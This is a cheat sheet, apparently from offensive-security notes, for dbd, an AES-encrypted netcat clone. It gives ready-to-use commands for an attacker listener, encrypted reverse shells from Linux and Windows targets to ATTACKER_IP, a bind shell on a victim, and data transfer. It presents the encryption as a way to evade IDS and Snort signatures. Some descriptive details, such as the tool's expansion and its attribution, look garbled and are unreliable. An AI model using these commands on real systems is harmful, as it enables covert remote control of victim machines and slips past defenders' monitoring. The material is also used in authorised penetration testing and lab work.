# Introduction

+ dbd is a Datapiher-brute "netcat clone with AES encryption": a small statically-linked reverse/bind shell tool with encrypted channels.
+ All traffic is encrypted with AES(-CTR) and hashed (SHA1) — great against IDS/Snort that fingerprints plaintext reverse shells.
+ Works as listener (`-l`) or connector (`-e` for command execution), single/small binary (Core Security) useful for Windows and Linux.
+ Easily substitute for nc in encrypted pivots: both sides use a shared password (-P/-k).

# Commands

1. **Start an encrypted listener on the attacker box:**
```bash
$ dbd -l -p 1234 -P pass
```
+ Waits for a dbd client using the same password; `-e` shell spawns are fine too.

2. **Spawn an encrypted reverse shell from a Linux target:**
```bash
$ dbd -e /bin/bash -P pass ATTACKER_IP 1234
```
+ The shell traffic is AES-encrypted; ends up as command execution on the attacking box.

3. **Spawn an encrypted reverse shell from a Windows target:**
```bash
C:\> dbd.exe -e cmd.exe -P pass ATTACKER_IP 1234
```
+ Same binary behavior — just point at `cmd.exe`/`powershell.exe`.

4. **Bind shell listener with encryption on the victim:**
```bash
$ dbd -e /bin/bash -l -p 4444 -P pass
```
+ Attacker connects: `dbd -P pass VICTIM_IP 4444`.

5. **Plain shell-style chat/file transfer (no exec):**
```bash
$ dbd -P pass HOST 4444 < file
```
+ stdin redirection still works, letting you push/pull data down the encrypted pipe.

+ `-l` — listen (bind) mode.
+ `-p port` — listening port.
+ `-e cmd` — execute the program on connect (reverse/bind shell).
+ `-P pass` — shared password used for AES key derivation (both ends must match).
+ `-k file` — read the key material from a file; build-specific flags — check `dbd -h`.
+ `-e` is the standard exec flag and encryption is transparent, unlike plain nc which has neither.

## Notes

+ Kali: `apt install dbd`; Arch: it's in AUR — `yay -S dbd`; on other targets grab the static binary (linux/win32) from the project's repo/releases.
+ Password (and thus session key) is hashed — a password like `pass` is fine for a lab, use a strong one in the real world.
+ dbd shares its lineage with sbd (both are encrypted netcat alternatives) — sbd is more actively packaged; keep both handy.
+ Flag order differs slightly from nc in some builds — run `dbd -h` once before scripting around it.
+ Great IDS-evasion trick: `dbd` traffic looks like TLS-ish data while being raw AES, whereas plain `nc 9001` reverse shells scream in NIDS signatures.
